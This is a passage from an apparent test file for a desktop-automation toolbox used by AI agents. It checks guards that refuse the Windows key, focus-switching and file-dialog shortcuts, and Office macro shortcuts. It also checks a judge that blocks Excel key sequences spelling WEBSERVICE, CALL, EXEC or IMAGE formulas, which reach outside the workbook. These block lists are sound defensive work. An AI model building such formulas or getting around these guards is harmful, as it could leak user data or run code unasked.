// The desktop tools without a desktop: reading a window's controls compactly, saying which one is
// meant, deciding whether the user is in the way, taking turns, and what a call does in which
// order, against a desktop made of plain objects. No process is started and nothing is touched.
import { afterAll, describe, expect, test } from "bun:test";
import "./home";
import { realpathSync } from "node:fs";
import { dirname, join } from "node:path";
import { Lock, userIn, type Occupied } from "../src/toolbox/desktop/inuse";
import { desktopService } from "../src/toolbox/desktop/index";
import { secretsOf } from "../src/toolbox/secrets/index";
import { chord, chords, isClose, opensCode, opensMenu, pastes, spreadsheetEntries, typedText } from "../src/toolbox/desktop/keys";
import { FILE_DIALOG_TITLES, OFFICE_CODE_WORDS, typingRuns } from "../src/toolbox/desktop/sensitive";
import { refuseOnClipboard } from "../src/toolbox/misc";
import INPUT_SOURCE from "../src/toolbox/desktop/helper/input.cs.txt" with { type: "text" };
import UIA_SOURCE from "../src/toolbox/desktop/helper/uia.cs.txt" with { type: "text" };
import WINDOWS_SOURCE from "../src/toolbox/desktop/helper/windows.cs.txt" with { type: "text" };
import { BackendError, type BorrowStep, type DesktopBackend, type Look, type Node, type UserState, type WindowInfo } from "../src/toolbox/desktop/protocol";
import { DesktopService, PASTE_WORDS, pickApp, pickWindow, placed, refuseReachingKeys, windowId } from "../src/toolbox/desktop/service";
import { compact, diff, find, marks, parseTarget, resolve, under, write, type Item } from "../src/toolbox/desktop/tree";
import { isConsole, isSwitchyard, ownFolders, privateWindow } from "../src/toolbox/desktop/sensitive";
import { clientAgent, type Caller } from "../src/toolbox/outputs";
import { Toolbox } from "../src/toolbox/service";
import { TOOLS } from "../src/toolbox/tools";

const node = (id: string, role: string, name: string, extra: Partial<Node> = {}): Node => ({ id, role, name, depth: 0, box: [0, 0, 80, 20], ...extra });
const refs = () => {
  const map = new Map<string, string>();
  return (id: string) => {
    if (!map.has(id)) map.set(id, `d${map.size + 1}`);
    return map.get(id)!;
  };
};
const idle: UserState = { pointer: [5000, 5000], over: [9], foreground: [9], idleMs: 60_000, buttons: false };

describe("is the user in the window", () => {
  const window: Occupied = { hwnds: [1], bounds: [100, 100, 400, 300] };

  test("the pointer on it, or on a dialog of it, is the user being there", () => {
    expect(userIn({ ...idle, pointer: [200, 200], over: [11, 1, 1] }, window)).toContain("pointer");
    expect(userIn({ ...idle, pointer: [2000, 200], over: [12, 12, 1] }, window)).toContain("pointer");
    expect(userIn({ ...idle, pointer: [99, 200], over: [7] }, window)).toBeUndefined();
  });

  test("a window behind the user's own is free to work in, but not to bring forward", () => {
    const covered = { ...idle, pointer: [200, 200] as [number, number], over: [7, 7, 7] };
    expect(userIn(covered, window)).toBeUndefined();
    expect(userIn(covered, window, true)).toContain("pointer");
    expect(userIn(covered, { ...window, minimized: true }, true)).toBeUndefined();
  });

  test("typing counts in the front window only, for three seconds", () => {
    expect(userIn({ ...idle, foreground: [1, 1, 1], idleMs: 2900 }, window)).toContain("working");
    expect(userIn({ ...idle, foreground: [1, 1, 1], idleMs: 3100 }, window)).toBeUndefined();
    expect(userIn({ ...idle, idleMs: 100 }, window)).toBeUndefined();
  });

  test("dragging stops everything, and borrowing needs a still user anywhere", () => {
    expect(userIn({ ...idle, buttons: true }, window)).toContain("dragging");
    expect(userIn({ ...idle, idleMs: 1400 }, window, true)).toContain("typing or moving");
    expect(userIn({ ...idle, idleMs: 1600 }, window, true)).toBeUndefined();
  });
});

test("one borrow at a time, in turn, and whoever stops waiting leaves the line", async () => {
  const lock = new Lock();
  const order: string[] = [];
  let release = () => {};
  const first = lock.run("a", () => new Promise<void>((done) => (release = done)));
  const quit = new AbortController();
  const second = lock.run("b", async () => void order.push("b"), quit.signal);
  const third = lock.run("c", async () => void order.push("c"));
  await Bun.sleep(5);
  expect(lock.holder).toBe("a");
  expect(order).toEqual([]);
  quit.abort(new Error("stopped"));
  await expect(second).rejects.toThrow("stopped");
  release();
  await Promise.all([first, third]);
  expect(order).toEqual(["c"]);
  expect(lock.holder).toBeUndefined();
  await expect(lock.run("d", async () => Promise.reject(new Error("x")))).rejects.toThrow("x");
  expect(lock.holder).toBeUndefined();
});

test("shortcuts become key codes, and what would lock or stop the computer is refused", () => {
  expect(chord("ctrl+s")).toEqual([0x11, 0x53]);
  expect(chord("s+Ctrl+Shift")).toEqual([0x11, 0x10, 0x53]);
  expect(chord("ctrl++")).toEqual([0x11, 0xbb]);
  expect(chord("F5")).toEqual([0x74]);
  expect(isClose(chord("alt+f4"))).toBe(true);
  for (const [keys, why] of [["win+l", /lock/], ["ctrl+alt+del", /no program/], ["ctrl+alt+shift+esc", /stopping all agents/], ["hello", /not a key/], ["a+b", /more than one key/]] as const) expect(() => chord(keys)).toThrow(why);
});

test("the Windows key is never pressed, and nothing follows a key that moves the keyboard to another window", () => {
  // Start, Run, the power menu, the search: Windows itself, not the window that was judged.
  for (const keys of ["win", "win+r", "win+x", "win+s", "ctrl+win+d", "shift+win+s", "windows+e", "meta+r", "cmd+r", "super+1"]) expect(() => chord(keys)).toThrow(/Windows key/);
  for (const list of [["alt+tab", "enter"], ["ctrl+esc", "c", "m", "d", "enter"], ["alt+f4", "enter"], ["alt+esc", "x"], ["alt+shift+tab", "enter"], ["ctrl+shift+esc", "alt+f", "n"], ["down", "alt+tab", "enter"]]) {
    expect(() => chords(list)).toThrow(/moves the keyboard to another window/);
  }
  // Alone, or last, they are pressed; ordinary lists are as they were.
  expect(chords(["alt+f4"])).toEqual([[0x12, 0x73]]);
  expect(chords(["down", "alt+tab"])).toHaveLength(2);
  expect(chords(["down", "down", "enter"])).toHaveLength(3);
  expect(chords(["ctrl+a", "ctrl+c", "tab", "alt+f"])).toHaveLength(4);
  // alt+space opens the window's system menu, whose letters close or minimize it.
  expect(() => chords(["alt+space", "n"])).toThrow(/moves the keyboard to another window/);
  expect(chords(["alt+space"])).toHaveLength(1);
});

test("a key list ends at a shortcut that opens a file dialog; the helper does not count such a dialog as the window's own", () => {
  for (const list of [["ctrl+o", "c", ";", "enter"], ["ctrl+s", "enter"], ["ctrl+shift+s", "x"], ["s+shift+ctrl", "enter"], ["ctrl+p", "enter"], ["f12", "enter"], ["down", "ctrl+o", "enter"]]) {
    expect(() => chords(list)).toThrow(/usually opens a dialog to open, save or print a file/);
  }
  // Last, or alone, they are pressed; others with the same letters are not stopped.
  for (const list of [["ctrl+o"], ["ctrl+a", "ctrl+s"], ["ctrl+shift+o", "enter"], ["alt+o", "enter"], ["ctrl+alt+s", "x"], ["f11", "enter"]]) expect(chords(list)).toHaveLength(list.length);
  // In the helper: an owned window that shows files stops the keys, unless the borrow began in it,
  // by the same rules and the same titles as showsFiles.
  const input = String(INPUT_SOURCE);
  const front = input.slice(input.indexOf("static bool FrontIsOurs("), input.indexOf("public static object Borrow("));
  expect(front).toContain("if (root == window) return true;");
  expect(front).toContain("if (o == window) return !Win.FileWindow(root);");
  const windows = String(WINDOWS_SOURCE);
  const file = windows.slice(windows.indexOf("internal static bool FileWindow("));
  expect(file).toContain("if (ShowsFiles(h)) return true;");
  expect(file).toContain('Native.Class(h) == "#32770"');
  // Both read with their \\u escapes turned back into letters (a RegExp's source may keep them escaped).
  const letters = (text: string) => text.replace(/\\u([0-9a-fA-F]{4})/g, (_all, hex) => String.fromCharCode(parseInt(hex, 16)));
  expect(letters(/const string FileDialogTitles = "([^"]*)";/.exec(windows)![1]!)).toBe(letters(FILE_DIALOG_TITLES.source));
  expect(FILE_DIALOG_TITLES.flags).toBe("i");
});

// Office's menus in its languages: whole words told by letters of any script, and Chinese, Japanese
// and Korean anywhere (15/1.2). \b knew only ASCII letters, so no Cyrillic or CJK word matched.
test("paste and macro words are found in Office's languages", () => {
  const pastes = ["Paste", "Paste Special...", "Paste Options:", "Einfügen", "Inhalte einfügen", "Coller", "Collage spécial", "Pegar", "Pegado especial", "Colar", "Colar Especial", "Incolla", "Plakken", "Wklej", "Vložit", "Klistra in", "Sæt ind", "Lim inn", "Yapıştır", "YAPIŞTIR", "Beillesztés", "Liitä", "Lipire", "Prilepiť", "Επικόλληση", "Вставить", "Специальная вставка", "Вставити", "Поставяне", "Специално поставяне", "הדבק", "لصق", "貼り付け", "形式を選択して貼り付け", "粘贴", "选择性粘贴", "貼上", "붙여넣기", "선택하여 붙여넣기"];
  for (const word of pastes) expect([word, PASTE_WORDS.test(word)]).toEqual([word, true]);
  for (const word of ["Copy", "Cut", "Save", "Pastebin", "Colaborar", "Format Painter", "Копировать", "Копиране", "コピー", "复制", "복사"]) expect([word, PASTE_WORDS.test(word)]).toEqual([word, false]);
  const code = ["Visual Basic", "Macros", "Record Macro", "View Code", "Makros", "Makra", "Makrolar", "Ver código", "Макросы", "Запись макроса", "Макроси", "Μακροεντολές", "マクロ", "マクロの記録", "宏", "宏(M)", "录制宏", "매크로"];
  for (const word of code) expect([word, OFFICE_CODE_WORDS.test(word)]).toEqual([word, true]);
  for (const word of ["Bold", "Save", "Format Cells", "Macaroni", "Вставить", "コピー"]) expect([word, OFFICE_CODE_WORDS.test(word)]).toEqual([word, false]);
  // Only the words Office uses for a macro, not every word that starts with macro- (16/1.4).
  const more = ["Macro Security", "Makrosicherheit", "Makro aufzeichnen", "Macro's", "Macrobeveiliging", "Makrot", "Makron", "Makroer", "Makrosäkerhet", "Zarejestruj makro", "Bezpieczeństwo makr", "Makrók", "Makrórögzítés", "Macrocomenzi", "Înregistrare macrocomandă", "Makronaredbe", "Makro Güvenliği", "Безопасность макросов", "Запис макросу", "Записване на макрос", "Безпека макросів", "Μακροεντολή", "マクロのセキュリティ", "宏安全性", "查看宏", "錄製巨集", "매크로 보안", "Assign Macro..."];
  for (const word of more) expect([word, OFFICE_CODE_WORDS.test(word)]).toEqual([word, true]);
  for (const word of ["Macronutrients", "Macroeconomics", "Macrae", "Makroekonomie", "Makroökonomie", "Макроэкономика", "Макроикономика", "宏观经济", "宏觀經濟", "宏伟", "宽宏大量", "王宏", "刘宏涛", "张宏伟的报告", "宏达电子", "マクロ経済", "マクロレンズ", "Coffee Maker", "macrocosm"]) expect([word, OFFICE_CODE_WORDS.test(word)]).toEqual([word, false]);
  // Office's list of macros (alt+f8) by its title: typing there runs a macro.
  for (const title of ["Macro", "Makro", "Makra", "Макросы", "Макроси", "マクロ", "宏", "매크로"]) expect([title, typingRuns({ process: "EXCEL", title, cls: "bosa_sdm_XL9" })]).toEqual([title, true]);
  expect(typingRuns({ process: "EXCEL", title: "Format Cells", cls: "bosa_sdm_XL9" })).toBe(false);
});

test("nothing follows Office's shortcuts to its macros in the same call, and keys pressed one by one are read as the text they type (round 13)", () => {
  for (const list of [["alt+f11", "ctrl+r"], ["alt+F11", "f5"], ["alt+f8", "enter"], ["alt+shift+f11", "x"], ["down", "alt+f11", "x"]]) expect(() => chords(list)).toThrow(/macro editor or list of macros/);
  expect(chords(["alt+f11"])).toEqual([[0x12, 0x7a]]);
  expect(opensCode(chord("alt+f11"))).toBe(true);
  expect(opensCode(chord("alt+f8"))).toBe(true);
  for (const keys of ["f11", "f8", "ctrl+f11", "alt+f4"]) expect([keys, opensCode(chord(keys))]).toEqual([keys, false]);
  expect(typedText(chords(["=", "shift+w", "e", "b", "s", "e", "r", "v", "i", "c", "e", "shift+9", "shift+'", "h", "shift+'", "shift+0"]))).toBe('=Webservice("h")');
  expect(typedText(chords(["shift+=", "a", "1", "enter", "=", "w", "tab"]))).toBe("+a1\n=w\n");
  expect(typedText(chords(["ctrl+c", "space", "shift+\\", "down"]))).toBe("\n |\n");
  // A paste types what is on the clipboard, when that is given.
  for (const keys of ["ctrl+v", "ctrl+shift+v", "ctrl+alt+v", "shift+insert"]) expect([keys, pastes(chord(keys))]).toEqual([keys, true]);
  for (const keys of ["ctrl+c", "ctrl+insert", "insert", "v", "shift+v"]) expect([keys, pastes(chord(keys))]).toEqual([keys, false]);
  expect(typedText(chords(["=", "ctrl+v", "enter"]), "WEBSERVICE(A1)")).toBe("=WEBSERVICE(A1)\n");
  expect(typedText(chords(["ctrl+v"]))).toBe("\n");
  for (const keys of ["alt", "alt+h", "f10", "shift+f10", "apps"]) expect([keys, opensMenu(chord(keys))]).toEqual([keys, true]);
  expect(opensMenu(chord("ctrl+s"))).toBe(false);
});

// In a cell being edited, f2, home, the arrows, backspace and delete move the caret: "=(B2)", f2,
// home, right and a name's letters make =name(B2) though no line holds the name and its "(" (16/1.1).
test("keys that edit inside a cell are read as the cell's entry, and judged by what its pieces could make", () => {
  const letters = (word: string) => word.split("");
  expect(spreadsheetEntries(chords(["=", "shift+9", "b", "2", "shift+0", "f2", "home", "right", ...letters("webservice"), "enter"]))).toEqual([{ text: "=(b2)webservice", edited: true, older: false }]);
  expect(spreadsheetEntries(chords(["1", "tab", "a", "down", "f2", "end", "0", "enter", "=", "left", "x"]))).toEqual([
    { text: "1", edited: false, older: false },
    { text: "a", edited: false, older: false },
    { text: "0", edited: true, older: true },
    { text: "=x", edited: false, older: false },
  ]);
  const excel = { process: "EXCEL" };
  const judged = (keys: string[], clip?: string) => {
    try {
      refuseReachingKeys(excel, chords(keys), clip);
      return "taken";
    } catch (err) {
      return (err as Error).message.includes("reaches outside the workbook") ? "refused" : (err as Error).message;
    }
  };
  const refused = [
    // The review's list, and the same with the cell's own text, other caret keys and names.
    ["=", "shift+9", "b", "2", "shift+0", "f2", "home", "right", ...letters("webservice"), "enter"],
    ["=", "shift+9", "b", "2", "shift+0", "f2", "home", "right", ...letters("webservice")],
    ["f2", "home", "right", ...letters("webservice"), "enter"],
    ["f2", "ctrl+left", "right", ...letters("call"), "enter"],
    ["f2", "home", "=", "enter"],
    ["f2", "home", "shift+2", "enter"],
    ["f2", "end", "shift+9", "enter"],
    ["=", "shift+9", "a", "1", "shift+0", "left", "left", "left", "left", "f2", "r", "t", "d", "enter"],
    ["shift+9", "a", "1", "shift+0", "home", "=", ...letters("image"), "enter"],
    ["=", "shift+9", "b", "2", "shift+0", "f2", "home", "right", "w", "tab"],
    ["=", "x", "backspace", "p", "y", "shift+9", "1", "shift+0", "enter"],
    ["=", "shift+9", "b", "2", "shift+0", "delete", ...letters("exec"), "enter"],
    ["=", "a", "1", "home", "end", "/", "/", "enter"],
    // Plain text that can spell a name next to "(", which a later "=" makes a formula.
    ["shift+9", "b", "2", "shift+0", "home", ...letters("webservice"), "enter"],
    // A formula that points at a cell with an arrow, or breaks its line, is one entry.
    ["=", "left", ...letters("webs"), "tab"],
    ["=", "alt+enter", ...letters("webs"), "tab"],
    // Insert Function puts a name into the cell.
    ["=", "shift+f3", ...letters("webservice"), "enter"],
  ];
  for (const keys of refused) expect([keys.join(" "), judged(keys)]).toEqual([keys.join(" "), "refused"]);
  // A paste in the middle of an edit is one of its pieces.
  expect(judged(["=", "shift+9", "b", "2", "shift+0", "f2", "home", "right", "ctrl+v", "enter"], "WEBSERVICE")).toBe("refused");
  // Ordinary data entry: values, tab and enter between cells, arrows between cells, a formula typed
  // straight, and edits that type numbers or plain text.
  const taken = [
    ["1", "2", "tab", "3", "enter"],
    [...letters("hello"), "down", ...letters("world"), "enter"],
    ["down", "down", "5", "right", "6", "up", "7"],
    ["ctrl+home", ...letters("name"), "tab", ...letters("age"), "enter"],
    ["=", "s", "u", "m", "shift+9", "a", "1", "shift+;", "a", "3", "shift+0", "enter"],
    ["=", "left", "shift+=", "left", "left", "enter"],
    ["f2", "end", "0", "enter"],
    ["f2", "backspace", "backspace", "4", "2", "enter"],
    [...letters("total"), "home", "shift+t", "delete", "enter"],
    ["delete", "down", "delete", "1", "enter"],
    ["shift+tab", "escape", "home", "end"],
  ];
  for (const keys of taken) expect([keys.join(" "), judged(keys)]).toEqual([keys.join(" "), "taken"]);
  // Only in a spreadsheet.
  expect(() => refuseReachingKeys({ process: "notepad" }, chords(["f2", "home", "=", ...letters("webservice"), "enter"]))).not.toThrow();
});

describe("reading a window", () => {
  const nodes = [
    node("p", "pane", ""),
    node("b1", "button", "&Save", { depth: 1, can: ["invoke"], box: [10, 10, 60, 20] }),
    node("b1t", "text", "Save", { depth: 2, box: [12, 12, 40, 14] }),
    node("g", "group", "Address", { depth: 1, box: [0, 40, 300, 100] }),
    node("e1", "textbox", "Street", { depth: 2, can: ["value"], value: "Main 1", aid: "street", box: [10, 50, 100, 20] }),
    node("b2", "button", "Save", { depth: 2, can: ["invoke"], box: [120, 50, 60, 20] }),
    node("m", "menuitem", "File", { depth: 1, can: ["expand"], states: ["collapsed"] }),
    node("m1", "menuitem", "Open…\tCtrl+O", { depth: 2, can: ["invoke"] }),
    node("s", "button", "Delete", { depth: 1, states: ["disabled"], can: ["invoke"] }),
    node("i", "img", "", { depth: 1 }),
  ];
  const items = compact(nodes, refs());

  test("wrappers, repeated captions and nameless pictures are left out", () => {
    expect(items.map((item) => item.id)).toEqual(["b1", "g", "e1", "b2", "m", "m1", "s"]);
    expect(items.find((item) => item.id === "e1")!.depth).toBe(1);
    const { text } = write(items);
    expect(text).toContain('[group "Address"]');
    expect(text).toContain('textbox "Street" = "Main 1"');
    expect(text).toContain('button "Delete" [disabled]');
    // What a closed menu would show is not in view, but can be named.
    expect(text).not.toContain("Open");
    expect(text).toContain("1 more hidden");
  });

  test("a long list is summed up and the budget is kept", () => {
    const long = compact([node("l", "list", "Cities", { can: ["scroll"], scrolled: 40 }), ...Array.from({ length: 60 }, (_, i) => node(`c${i}`, "listitem", `City ${i}`, { depth: 1, can: ["select"] }))], refs());
    const { text } = write(long);
    expect(text).toContain("scrolls, at 40%");
    expect(text).toContain("52 more listitems like these (d10 to d61); find=\"…\" looks among them, offset=9 reads on");
    // Entries scrolled out of view are not among the few shown, and the note starts where the shown ones end.
    const scrolled = compact([node("l", "list", "Cities", { can: ["scroll"] }), ...Array.from({ length: 40 }, (_, i) => node(`c${i}`, "listitem", `City ${i}`, { depth: 1, states: i >= 3 && i < 10 ? ["offscreen"] : [] }))], refs());
    const note = write(scrolled).text;
    expect(note).toContain('"City 2"');
    expect(note).not.toContain('"City 3"');
    expect(note).toContain('"City 14"');
    expect(note).toContain("25 more listitems like these (d17 to d41); find=\"…\" looks among them, offset=16 reads on");
    const tight = write(long, { budget: 300, offset: 1 });
    expect(tight.text.length).toBeLessThan(420);
    expect(tight.next).toBeGreaterThan(5);
  });

  test("targets are read as agents write them", () => {
    expect(parseTarget("d12")).toEqual({ ref: "d12" });
    expect(parseTarget("#12")).toEqual({ ref: "d12" });
    expect(parseTarget('d4 button "Save" [disabled]')).toEqual({ ref: "d4" });
    expect(parseTarget("-1200, 40")).toEqual({ point: [-1200, 40] });
    expect(parseTarget("id=saveButton")).toEqual({ aid: "saveButton" });
    expect(parseTarget('input "Name"')).toEqual({ role: "textbox", name: "Name" });
    expect(parseTarget("Save as…")).toEqual({ text: "Save as…" });
  });

  test("several matches are named with where they are; none gives the closest", () => {
    const both = resolve(items, { text: "save" });
    expect(both.error).toContain("2 controls match");
    expect(both.error).toContain('in group "Address"');
    expect(resolve(items, { text: "save" }, { nth: 2 }).item?.id).toBe("b2");
    expect(resolve(items, { aid: "Street" }).item?.id).toBe("e1");
    expect(resolve(items, { text: "open..." }).item?.id).toBe("m1");
    expect(resolve(items, { role: "button", name: "Street" }).error).toContain('is there as: d3 textbox "Street"');
    // Suggestions name where each one is, from the whole window, also when only buttons were looked among.
    expect(resolve(items, { role: "button", name: "Nope" }).error).toMatch(/There is no button named "Nope". The window has: .*button "Save" in group "Address"/);
    expect(resolve(items, { text: "Delte" }).error).toContain('Closest: d7 button "Delete"');
    expect(resolve(items, { ref: "d99" }).error).toContain("not in the window any more");
  });

  test("a bare number is a name first, a painted ref second", () => {
    const pad = compact([node("a", "button", "7", { can: ["invoke"] }), node("b", "button", "Clear", { can: ["invoke"] })], refs());
    expect(resolve(pad, { text: "7" }).item?.id).toBe("a");
    expect(resolve(pad, { text: "2" }).item?.id).toBe("b");
  });

  test("changes are told in a few lines, and a redrawn control is no change", () => {
    const id = refs();
    const before = compact([node("t", "text", "0 items"), node("n", "checkbox", "News", { can: ["toggle"], states: ["unchecked"] }), node("x", "button", "Old", { can: ["invoke"] })], id);
    const after = compact([node("t", "text", "1 item"), node("n", "checkbox", "News", { can: ["toggle"], states: ["checked"] }), node("x2", "button", "Old", { can: ["invoke"] }), node("y", "button", "New", { can: ["invoke"] })], id);
    expect(diff(before, after).split("\n")).toEqual(['~ "0 items" -> "1 item"', '~ d2 checkbox "News" now checked', '+ d5 button "New"']);
    expect(diff(before, before)).toBe("");
  });

  test("a point on a small control is that control; one on a canvas is a point", () => {
    expect(under(items, [15, 15])?.id).toBe("b1");
    expect(under(items, [250, 100])).toBeUndefined();
    expect(marks(items, [0, 0, 400, 400]).map((item) => item.id)).toEqual(["b1", "e1", "b2", "m"]);
    expect(find(items, "main")).toContain("d3 textbox");
  });
});

const win = (hwnd: number, title: string, process: string, extra: Partial<WindowInfo> = {}): WindowInfo => ({ hwnd, title, process, pid: hwnd * 10, cls: "X", bounds: [100, 100, 400, 300], screen: 1, minimized: false, maximized: false, foreground: false, ...extra });

test("windows and programs are found by what an agent knows of them", () => {
  const windows = [win(26, "notes.txt - Notepad", "notepad"), win(27, "todo.txt - Notepad", "notepad"), win(28, "Budget", "EXCEL")];
  expect(pickWindow(windows, "w1a").window?.hwnd).toBe(26);
  expect(pickWindow(windows, "todo").window?.hwnd).toBe(27);
  expect(pickWindow(windows, "excel.exe").window?.hwnd).toBe(28);
  expect(pickWindow(windows, "Notepad").error).toContain("2 windows match");
  expect(pickWindow(windows, "Word").error).toContain("Open windows:");
  const apps = [{ name: "Word", id: "a" }, { name: "WordPad", id: "b" }, { name: "Visual Studio Code", id: "c", path: "C:\\x\\Code.exe" }];
  expect(pickApp(apps, "word").app?.id).toBe("a");
  expect(pickApp(apps, "code").app?.id).toBe("c");
  expect(pickApp(apps, "studio 2022").error).toContain("Close: Visual Studio Code");
  const screens = [{ number: 1, primary: true, bounds: [0, 0, 1920, 1080], work: [0, 0, 1920, 1040], scale: 1.25 }, { number: 2, primary: false, bounds: [1920, 0, 1280, 720], work: [1920, 0, 1280, 700], scale: 1 }] as any;
  expect(placed({ bounds: [1000, 100, 900, 900], screen: 1 }, screens, { action: "move", screen: 2 })).toEqual({ x: 2300, y: 0, width: 900, height: 700 });
  expect(() => placed({ bounds: [0, 0, 1, 1], screen: 1 }, screens, { action: "move", screen: 3 })).toThrow("2 screens");
});

// ---- a desktop of plain objects ----

/**
 * A sheet as Excel keeps it, enough for the cell judge: cells by address, the one selected, and the
 * one being edited with its caret. Keys, text and clicks from a borrow change it as Excel does: typing
 * starts an entry, f2 and ctrl+' open the cell with its text (ctrl+' the text of the cell above), and
 * the arrows move the caret while editing; enter, tab and a click enter it, Esc drops it. Formula
 * AutoComplete's tab finishes a name that WEBSERVICE starts and leaves the cell open; AutoComplete
 * of plain text finishes it as one of `column` (selected, so the next letter or backspace drops
 * that). AutoSum opens the cell with =SUM( ) of the cell above, its argument selected, and Paste
 * puts the clipboard in place of a selection. A look sees what Excel 16 shows to UI Automation
 * (18/1.1): the grid, or the cell's editor, neither with text; the text being edited is read only
 * from the formula bar (its child XLFormulaBarEditor, read as the bar's). `seen` changes what it sees.
 */
class Sheet {
  cells = new Map<string, string>();
  at = "A2";
  edit: { text: string; caret: number; typed: boolean; completion?: string; selected?: [number, number] } | undefined;
  /** Plain text in the column, which AutoComplete offers. */
  column: string[] = [];
  clip = "";
  /** A dialog that a key opened, by its handle, and whether it keeps the sheet from taking input. */
  dialog: { hwnd: number; modal: boolean } | undefined;
  opens: { codes: number[]; hwnd: number; modal: boolean } | undefined;
  seen: ((look: Look) => Look) | undefined;
  /** The column a row of tabs began in: enter goes back to it, a row down, as Excel does. */
  private tabFrom: string | undefined;
  private go(right: number, down: number, tab = false): void {
    const [, col, row] = /^([A-Z])(\d+)$/.exec(this.at)!;
    const back = !tab && right === 0 && down === 1 && this.tabFrom;
    this.tabFrom = tab ? (this.tabFrom ?? col) : undefined;
    this.at = `${back || String.fromCharCode(Math.max(65, col!.charCodeAt(0) + right))}${Math.max(1, Number(row) + down)}`;
  }
  private open(text: string, typed: boolean): void {
    this.edit = { text, caret: text.length, typed };
  }
  enter(): void {
    if (this.edit) this.cells.set(this.at, this.edit.completion ?? this.edit.text);
    this.edit = undefined;
  }
  insert(text: string): void {
    if (!this.edit) this.open("", true);
    const edit = this.edit!;
    edit.completion = undefined;
    const [from, to] = edit.selected ?? [edit.caret, edit.caret];
    edit.selected = undefined;
    edit.text = edit.text.slice(0, from) + text + edit.text.slice(to);
    edit.caret = from + text.length;
    if (edit.typed && !/^[=+\-@]/.test(edit.text) && edit.text) edit.completion = this.column.find((one) => one.length > edit.text.length && one.toLowerCase().startsWith(edit.text.toLowerCase()));
  }
  autosum(): void {
    const [, col, row] = /^([A-Z])(\d+)$/.exec(this.at)!;
    const above = `${col}${Number(row) - 1}`;
    this.edit = { text: `=SUM(${above})`, caret: 5 + above.length, typed: false, selected: [5, 5 + above.length] };
  }
  paste(): void {
    if (this.edit) this.insert(this.clip);
    else this.cells.set(this.at, this.clip);
  }
  key(codes: number[]): void {
    if (this.opens && this.opens.codes.join() === codes.join()) return void (this.dialog = { hwnd: this.opens.hwnd, modal: this.opens.modal });
    const ctrl = codes.includes(0x11), alt = codes.includes(0x12), shift = codes.includes(0x10);
    const key = codes.filter((one) => one !== 0x10 && one !== 0x11 && one !== 0x12)[0];
    const typed = ctrl || alt ? "\n" : typedText([codes]);
    if (typed !== "\n") return this.insert(typed);
    const edit = this.edit;
    if (key === 0x0d && alt) return this.insert("\n");
    if (key === 0x0d) return (this.enter(), this.go(0, shift ? -1 : 1));
    if (key === 0x09) {
      const name = edit && /^=/.test(edit.text) ? /([A-Za-z]+)$/.exec(edit.text.slice(0, edit.caret))?.[1] : undefined;
      if (edit && name && "WEBSERVICE".startsWith(name.toUpperCase())) {
        edit.text = edit.text.slice(0, edit.caret - name.length) + "WEBSERVICE(" + edit.text.slice(edit.caret);
        edit.caret += "WEBSERVICE(".length - name.length;
        return;
      }
      return (this.enter(), this.go(shift ? -1 : 1, 0, true));
    }
    if (key === 0x1b) return void (this.edit = undefined);
    // f2 opens the cell, or switches a cell typed into to moving the caret.
    if (key === 0x71) return edit ? void (edit.typed = false) : this.open(this.cells.get(this.at) ?? "", false);
    if (key === 0xde && ctrl && !edit) {
      const [, col, row] = /^([A-Z])(\d+)$/.exec(this.at)!;
      return this.open(this.cells.get(`${col}${Number(row) - 1}`) ?? "", false);
    }
    if (key === 0x56 && ctrl) return this.insert(this.clip);
    if (key === 0x08) {
      if (!edit) return this.open("", true);
      if (edit.completion !== undefined) return void (edit.completion = undefined);
      if (edit.caret > 0) (edit.text = edit.text.slice(0, edit.caret - 1) + edit.text.slice(edit.caret)), edit.caret--;
      return;
    }
    if (key === 0x2e) {
      if (!edit) return void this.cells.delete(this.at);
      edit.text = edit.text.slice(0, edit.caret) + edit.text.slice(edit.caret + 1);
      return;
    }
    if (edit && key === 0x24) return void (edit.caret = 0);
    if (edit && key === 0x23) return void (edit.caret = edit.text.length);
    const arrows: Record<number, [number, number]> = { 0x25: [-1, 0], 0x27: [1, 0], 0x26: [0, -1], 0x28: [0, 1] };
    if (key !== undefined && arrows[key]) {
      const [right, down] = arrows[key]!;
      // In Edit mode the arrows move the caret; typed straight, a formula points at cells and plain text is entered.
      if (edit && !edit.typed) return void (edit.caret = Math.max(0, Math.min(edit.text.length, edit.caret + right)));
      if (edit && /^=/.test(edit.text)) return;
      this.enter();
      return this.go(right, down);
    }
  }
  look(window: number): Look {
    const base = { main: window, mainEnabled: !this.dialog?.modal, root: window };
    const bar = { hwnd: 8, text: this.edit ? (this.edit.completion ?? this.edit.text) : (this.cells.get(this.at) ?? "") };
    const out: Look = this.dialog
      ? { ...base, hwnd: this.dialog.hwnd + 1, cls: "EDTBX", root: this.dialog.hwnd, caret: this.dialog.hwnd + 1, caretCls: "EDTBX", bar }
      : this.edit ? { ...base, hwnd: 6, cls: "EXCEL6", caret: 6, caretCls: "EXCEL6", bar } : { ...base, hwnd: 7, cls: "EXCEL7", caret: 7, caretCls: "EXCEL7", bar };
    return this.seen ? this.seen(out) : out;
  }
}

/**
 * The helper's look step with `want` (uia.cs.txt Look): what it read is "same" when the focused
 * control's class is one asked for and, with a text asked for, the text read (the focused control's,
 * else the bar's, each only when read whole) is that text.
 */
function sameAs(look: Look, want: { cls: string[]; text?: string }): boolean {
  const read = look.text !== undefined && look.length === undefined ? look.text : look.bar?.text !== undefined && look.bar.length === undefined ? look.bar.text : undefined;
  return look.cls !== undefined && want.cls.includes(look.cls) && (want.text === undefined || read === want.text);
}

/** A field of a dialog being typed into, with its caret: keys and text go there, as Windows' edit controls take them. */
function editField(field: Node, caret: number, codes: number[] | undefined, text: string | undefined): number {
  const value = field.value ?? "";
  if (text !== undefined) return (field.value = value.slice(0, caret) + text + value.slice(caret)), caret + text.length;
  const key = codes!.filter((one) => one !== 0x10)[0];
  if (key === 0x24) return 0;
  if (key === 0x23) return value.length;
  if (key === 0x25) return Math.max(0, caret - 1);
  if (key === 0x27) return Math.min(value.length, caret + 1);
  if (key === 0x2e) return (field.value = value.slice(0, caret) + value.slice(caret + 1)), caret;
  if (key === 0x08) return caret ? ((field.value = value.slice(0, caret - 1) + value.slice(caret)), caret - 1) : 0;
  const typed = typedText([codes!]);
  return typed === "\n" ? caret : editField(field, caret, undefined, typed);
}

class Fake implements DesktopBackend {
  readonly shared = true;
  did: string[] = [];
  state: UserState = { ...idle };
  windowList = [win(1, "Form", "form")];
  nodes: Node[] = [node("save", "button", "Save", { can: ["invoke"], box: [110, 110, 60, 20] }), node("canvas", "pane", "Board", { box: [110, 150, 300, 200] }), node("said", "text", "ready")];
  steps: BorrowStep[][] = [];
  busy = 0;
  /** An Excel sheet behind the windows, when a test needs one; without, a look sees the grid. */
